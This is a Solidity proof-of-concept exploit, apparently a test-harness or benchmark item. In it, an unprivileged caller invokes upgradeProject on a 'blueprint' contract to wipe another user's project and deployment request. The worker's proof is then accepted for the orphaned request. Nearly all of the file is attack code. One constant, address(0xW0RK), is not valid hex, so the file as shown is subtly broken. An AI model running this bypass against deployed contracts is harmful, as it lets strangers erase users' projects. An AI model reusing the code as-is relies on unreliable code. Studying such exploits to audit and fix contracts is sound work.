// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_421_L08_r1 is ExhibitHarness {
    address internal constant ALICE = address(0xA11CE1);
    address internal constant BOB = address(0xB0B);
    address internal constant WORKER = address(0xW0RK);

    bytes32 internal constant PROJ = keccak256("exploit-project");
    string internal constant PROPOSAL = "base64-proposal";
    string internal constant SERVER = "https://example.com";
    string internal constant PROOF = "base64-proof";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(BOB);

        // Alice creates a project and a private deployment request assigned to WORKER.
        vm.prank(ALICE);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            PROJ, PROPOSAL, WORKER, SERVER
        );

        // Bob, an unprivileged caller, nullifies Alice's deployment request ID.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, PROJ);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify the deployment request ID was nullified.
        (address solver, bytes32 propReq, bytes32[] memory depList) = blueprint.getProjectInfo(PROJ);
        assertEq(solver, address(0), "solver not cleared");
        assertEq(propReq, bytes32(0), "proposal request not cleared");
        assertEq(depList.length, 0, "deployment list not cleared");

        // Worker still submits proof for the now-orphaned request; it succeeds.
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(PROJ, requestID, PROOF);
        assertEq(blueprint.getDeploymentProof(requestID), PROOF, "proof not stored");
    }
}
